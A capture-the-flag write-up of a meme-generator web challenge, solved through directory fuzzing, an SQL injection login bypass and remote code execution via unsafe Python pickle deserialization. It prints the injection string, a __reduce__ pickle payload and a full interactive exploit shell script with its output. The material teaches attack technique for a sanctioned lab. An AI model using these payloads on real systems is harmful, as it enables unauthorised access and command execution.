### MemeMas
---

In this warmup web challenge we are given a link to a webpage. It is a meme-template generator website.

<img src="/mememas/frontpage.png" alt="MemeMas Frontpage" width="600">
_MemeMas Frontpage_

#### Flag 1
---

Navigating the site, we can only see the option to login, but we do not have any credentials.

<img src="/mememas/login.png" alt="MemeMas login page" width="600">
_MemeMas login page_

Logically, we can suspect that there may be a registration endpoint too. Just because the website isn't linking to the endpoint, doesn't mean that it doesn't exist. Since the login page is `/login`, the most obvious guess is `/register`, which works. There is also the option to bruteforce directories.

```terminal
ldb33㉿kali $ ffuf -u 'http://mememas.samurai.nu:28226/FUZZ' -w /usr/share/dirb/wordlists/common.txt 
________________________________________________

 :: Method           : GET
 :: URL              : http://mememas.samurai.nu:28226/FUZZ
 :: Wordlist         : FUZZ: /usr/share/dirb/wordlists/common.txt
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
________________________________________________
<SNIP>
registration            [Status: 200, Size: 4034, Words: 496, Lines: 103, Duration: 107ms]
register                [Status: 200, Size: 4034, Words: 496, Lines: 103, Duration: 113ms]
<SNIP>
:: Progress: [4614/4614] :: Job [1/1] :: 455 req/sec :: Duration: [0:00:27] :: Errors: 0 ::
```

This is where we will find the first flag. At the time of writing this, there were more than double as many solves for flag two than flag one, which highlights the importance of thorough enumeration as the second flag can be found without ever finding the registration endpoint. It is a good habit to always check the source code for comments.

<img src="/mememas/register_source_code.png" alt="MemeMas registration page source code" width="600">
_MemeMas registration page source code_

We find the first flag: `O24{H0_H0_H0_H1DD3N_S1GNUP_P4G3}`

#### Flag 2
---

The second flag is found when you log in as admin. The login endpoint is vulnerable to **SQL Injection** in the `username` parameter. A simple bypass like `admin' -- -` will comment out the part of the query that checks the password and allow us to login as admin.

This works because the server, which is a python flask app reads input like this (I leaked the source code after retrieving flag 3)

```py
f"SELECT id, username FROM users WHERE username = \'{username}\' AND password = \'{password}\'"
```

So with `admin' -- -` as username the query becomes:

```sql
SELECT id, username FROM users WHERE username = 'admin' -- -' AND password = 'x'
```

We can now login as admin and retrieve the flag.

<img src="/mememas/logged_in_as_admin.png" alt="Logged in as admin after SQL Injection" width="600">
_Logged in as admin after SQL Injection_

Flag 2: `O24{N4UGHTY_SQL1_M4D3_M3_4DM1N}`

#### Flag 3
---

Logged in to the website, we have the option to create new memes from templates, and to import memes into the meme editor from a share link.

<img src="/mememas/logged_in.png" alt="MemeMas Gallery" width="800">
_MemeMas Gallery_

Note that the second template isn't actually a meme, but a _hint_.

We can edit our hilarious meme, and press **Get share link** to generate a link that is ready to be imported.

<img src="/mememas/editing_template.png" alt="Getting a share link in the meme editor" width="600">
_Getting a share link in the meme editor_

The link looks like this
```url
http://mememas.samurai.nu:28226/share/view?d=gASVlQEAAAAAAAB9lCiMBWl0ZW1zlF2UKH2UKIwEdGV4dJSMAJSMAXiURz_gAAAAAAAAjAF5lEc_uZmZmZmZmowEc2l6ZZRLNIwFY29sb3KUjAcjZmZmZmZmlIwHb3V0bGluZZSMByMwMDAwMDCUjARmb250lIwGaW1wYWN0lIwIcm90YXRpb26USwB1fZQoaARoBWgGRz_gAAAAAAAAaAdHP9euFHrhR65oCEsoaAmMByNmZmZmZmaUaAuMByMwMDAwMDCUaA2MBmltcGFjdJRoD0sAdX2UKGgEaAVoBkc_4AAAAAAAAGgHRz_kKPXCj1wpaAhLKGgJjAcjZmZmZmZmlGgLjAcjMDAwMDAwlGgNjAZpbXBhY3SUaA9LAHV9lChoBGgFaAZHP-AAAAAAAABoB0c_7MzMzMzMzWgISzRoCYwHI2ZmZmZmZpRoC4wHIzAwMDAwMJRoDYwGaW1wYWN0lGgPSwB1ZYwIdGVtcGxhdGWUjBgwLURheXMtV2l0aG91dC1MZW5ueS5wbmeUjAV0aXRsZZSMBHRlc3SUdS4=
```


The `d` parameter contains a base64-encoded string, but we can't simply decode it.

```terminal
ldb33㉿kali $ echo -n <BASE64_STRING> | base64 -d      
���}�(�items�]�(}�(�text����x�Gbase64: invalid input
```

From experience, I recognize the prefix `gASV` to be a **python pickle**. A python pickle is a serialized representation of a python object, created using the python pickle library.

`gASV` represents some bytes that a python pickle starts with. 
```terminal
ldb33㉿kali $ echo -n gASV | base64 -d | xxd 
00000000: 8004 95                                  ...
```
- Bytes `8004`: 80 is the `PROTO` opcode, 04 indicates protocol version 4
- Byte `95`: `FRAME` opcode, indicates the beginning of a new frame

We don't need to understand the structure of a python pickle, we just need to recognize that it is a pickle and know that deserialization of arbitrary python pickles is a known vulnerability that leads to **remote code execution** (RCE). If we can control the pickle, and the server deserializes it using `pickle.loads`, we have RCE.

We can view the content of the pickle using an online pickle viewer, I found one by **DevToolLab** where we can just paste the base64 string.

<img src="/mememas/viewing_pickle.png" alt="Viewing the pickle content" width="800">
_Viewing the pickle content_

We can see the structure of the python object. The next step is to recreate the python object, edit the `title` in the dict, dump the object using `pickle.dumps`, and see if the server accepts our payload.

```python
import pickle
import base64

payload = {
  "items": [
    {
      "text": "",
      "x": 0.5,
      "y": 0.1,
      "size": 52,
      "color": "#ffffff",
      "outline": "#000000",
      "font": "impact",
      "rotation": 0
    },
    {
      "text": "",
      "x": 0.5,
      "y": 0.37,
      "size": 40,
      "color": "#ffffff",
      "outline": "#000000",
      "font": "impact",
      "rotation": 0
    },
    {
      "text": "",
      "x": 0.5,
      "y": 0.63,
      "size": 40,
      "color": "#ffffff",
      "outline": "#000000",
      "font": "impact",
      "rotation": 0
    },
    {
      "text": "",
      "x": 0.5,
      "y": 0.9,
      "size": 52,
      "color": "#ffffff",
      "outline": "#000000",
      "font": "impact",
      "rotation": 0
    }
  ],
  "template": "0-Days-Without-Lenny.png",
  "title": "My New Epic Meme Title" # Edited title here, original was "test"
}

raw = pickle.dumps(payload, protocol=4)
code = base64.urlsafe_b64encode(raw).decode()

print(code)
```

We run the script to get the code, and load it on the website. 
<img src="/mememas/load_meme.png" alt="Loading our python pickle" width="800">
_Loading our python pickle_

We can see that the temple editor loads with our edited title, so our payload works.

<img src="/mememas/meme_editor_new_title.png" alt="Checking the output of the loaded meme template" width="800">
_Checking the output of the loaded meme template_


We have now confirmed that we have the right structure that the server deserializes.

There is a method called `__reduce__`, which as far as I understand will tell pickle to execute and call a function during reconstruction. This means that if we serialize an object with a `__reduce__` method, we can tell pickle to run arbitrary code. For example, the following code will run `os.system` with the argument `whoami`.

```python
import os

class RCE:
    def __reduce__(self):
        cmd = 'whoami'
        return os.system, (cmd,)
```

For our purposes we need a way to retrieve the output of the command, and for that we can use `subprocess.check_output` as such:

```python
import subprocess

class RCE:
    def __reduce__(self):
        return (
            subprocess.check_output,
            (["/bin/sh", "-c", command],),
        )
```

This ensures that the output of the command is returned.

To incorporate it in the payload we determined earlier, we can assign an `RCE` class instance as the value for the  `Title` key. The output of the command would then be included in the html response as the meme title.

Here is an example script to generate malicious pickles that will place command output in the meme title.
```python
import pickle
import subprocess
import base64

def get_code(command):
    class RCE:
        def __reduce__(self):
            return (
                subprocess.check_output,
                (["/bin/sh", "-c", command],),
            )

    payload = {
      "items": [
        # <SNIP>
      ],
      "template": "0-Days-Without-Lenny.png",
      "title": RCE() # Malicious class here
  }

    raw = pickle.dumps(payload, protocol=4)
    code = base64.urlsafe_b64encode(raw).decode()
    return code

while True:
    user_input = input("cmd: ")
    if user_input == 'exit' or user_input == 'q':
        exit()

    print(get_code(user_input))
```

We can then generate our malicious pickle and import it as a template.

```terminal
ldb33㉿kali $ python3 make_pickle.py 
cmd: ls -la
gASVhwEAAAAAAAB9lCiMBWl0ZW1zlF2UKH2UKIwEdGV4dJSMAJSMAXiURz_gAAAAAAAAjAF5lEc_uZmZmZmZmowEc2l6ZZRLNIwFY29sb3KUjAcjZmZmZmZmlIwHb3V0bGluZZSMByMwMDAwMDCUjARmb250lIwGaW1wYWN0lIwIcm90YXRpb26USwB1fZQoaARoBWgGRz_gAAAAAAAAaAdHP9euFHrhR65oCEsoaAloCmgLaAxoDWgOaA9LAHV9lChoBGgFaAZHP-AAAAAAAABoB0c_5Cj1wo9cKWgISyhoCWgKaAtoDGgNaA5oD0sAdX2UKGgEaAVoBkc_4AAAAAAAAGgHRz_szMzMzMzNaAhLNGgJaApoC2gMaA1oDmgPSwB1ZYwIdGVtcGxhdGWUjBgwLURheXMtV2l0aG91dC1MZW5ueS5wbmeUjAV0aXRsZZSMCnN1YnByb2Nlc3OUjAxjaGVja19vdXRwdXSUk5RdlCiMBy9iaW4vc2iUjAItY5SMBmxzIC1sYZRlhZRSlHUu
```

We can see that the output of `ls -la` is placed in the meme title.

<img src="/mememas/RCE.png" alt="RCE output in the meme Title" width="800">
_RCE output in the meme Title_

Here it is in a more readable format:
```
total 132
drwxr-xr-x 1 root root  4096 Dec 14 13:11 .
drwxr-xr-x 1 root root  4096 Dec 14 12:26 ..
-rw-r--r-- 1 root root   492 Nov 30 21:29 Dockerfile
-rw-r--r-- 1 root root  1273 Dec 14 12:31 agent_hits.log
-rw-r--r-- 1 root root  7833 Nov 30 21:29 anti_agent.py
-rw-r--r-- 1 root root 30352 Nov 30 21:29 app.py
-rwxr-xr-x 1 root root   320 Nov 30 21:29 docker-entrypoint.sh
-rw-r--r-- 1 root root    33 Nov 30 21:29 flag.txt
-rw-r--r-- 1 root root 53248 Dec 14 13:11 memeforge.db
-rw-r--r-- 1 root root    39 Nov 30 21:29 requirements.txt
drwxr-xr-x 6 root root  4096 Nov 30 21:29 static
drwxr-xr-x 2 root root  4096 Nov 30 21:29 templates
```

I already had a full exploit script ready because this challenge was given to IT-Högskolan students under a different name a couple of weeks earlier (for this reason I waited with this challenge until someone else took first blood). This script simulates a shell by automating the flow of obtaining a session via SQLI, generating a pickle, submitting the pickle, and retrieving the output. Full exploit script:


```python
import base64
import pickle
import requests
import subprocess
import html
from bs4 import BeautifulSoup
import ast

URL="http://mememas.samurai.nu:28226"

def get_session():
    body = "username=admin' -- -&password=a" # sqli login bypass
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
    }

    session = requests.Session()

    r = session.post(
        f"{URL}/login",
        data=body,
        headers=headers,
        timeout=30,
        allow_redirects=False
    )

    if (r.status_code != 302):
        print("Could not obtain session")
        exit()

    return session

def get_code(command):
    class RCE:
        def __reduce__(self):
            return (
                subprocess.check_output,
                (["/bin/sh", "-c", command],),
            )

    payload = {
      "items": [
        {
          "text": "",
          "x": 0.5,
          "y": 0.1,
          "size": 52,
          "color": "#ffffff",
          "outline": "#000000",
          "font": "impact",
          "rotation": 0
        },
        {
          "text": "",
          "x": 0.5,
          "y": 0.37,
          "size": 40,
          "color": "#ffffff",
          "outline": "#000000",
          "font": "impact",
          "rotation": 0
        },
        {
          "text": "",
          "x": 0.5,
          "y": 0.63,
          "size": 40,
          "color": "#ffffff",
          "outline": "#000000",
          "font": "impact",
          "rotation": 0
        },
        {
          "text": "",
          "x": 0.5,
          "y": 0.9,
          "size": 52,
          "color": "#ffffff",
          "outline": "#000000",
          "font": "impact",
          "rotation": 0
        }
      ],
      "template": "0-Days-Without-Lenny.png",
      "title": RCE()
    }

    raw = pickle.dumps(payload, protocol=4)
    code = base64.urlsafe_b64encode(raw).decode()
    return code

def parse_result(text):
    soup = BeautifulSoup(text, "html.parser")
    tag = soup.find("input", id="f-title")
    value = tag["value"] if tag else None
    return ast.literal_eval(value).decode()

def send_request(code, session):
    headers = {
        "Content-Type": "application/x-www-form-urlencoded",
    }

    body = "code=" + requests.utils.quote(f"{URL}/share/view?d={code}", safe="")

    r = session.post(
        f"{URL}/import",
        data=body,
        headers=headers,
        allow_redirects=True,
        timeout=30
    )

    return parse_result(r.text)

def shell():
    session = get_session()
    while True:
        command = input("$ ")
        if command == "exit":
            print("Exiting...")
            exit()
        code = get_code(command)
        output = send_request(code, session)
        print(output)

shell()
```
{: file="shell.py" }

I then ran it to read the flag.

```terminal
ldb33㉿kali $ python3 shell.py
$ ls -la
total 132
drwxr-xr-x 1 root root  4096 Dec 14 13:11 .
drwxr-xr-x 1 root root  4096 Dec 14 12:26 ..
-rw-r--r-- 1 root root   492 Nov 30 21:29 Dockerfile
-rw-r--r-- 1 root root  1273 Dec 14 12:31 agent_hits.log
-rw-r--r-- 1 root root  7833 Nov 30 21:29 anti_agent.py
-rw-r--r-- 1 root root 30352 Nov 30 21:29 app.py
-rwxr-xr-x 1 root root   320 Nov 30 21:29 docker-entrypoint.sh
-rw-r--r-- 1 root root    33 Nov 30 21:29 flag.txt
-rw-r--r-- 1 root root 53248 Dec 14 13:11 memeforge.db
-rw-r--r-- 1 root root    39 Nov 30 21:29 requirements.txt
drwxr-xr-x 6 root root  4096 Nov 30 21:29 static
drwxr-xr-x 2 root root  4096 Nov 30 21:29 templates

$ cat flag.txt
O24{P1CKL3_R1CK_S4V3D_CHR1STM4S}

$ exit
Exiting...
```

Flag 3: `O24{P1CKL3_R1CK_S4V3D_CHR1STM4S}`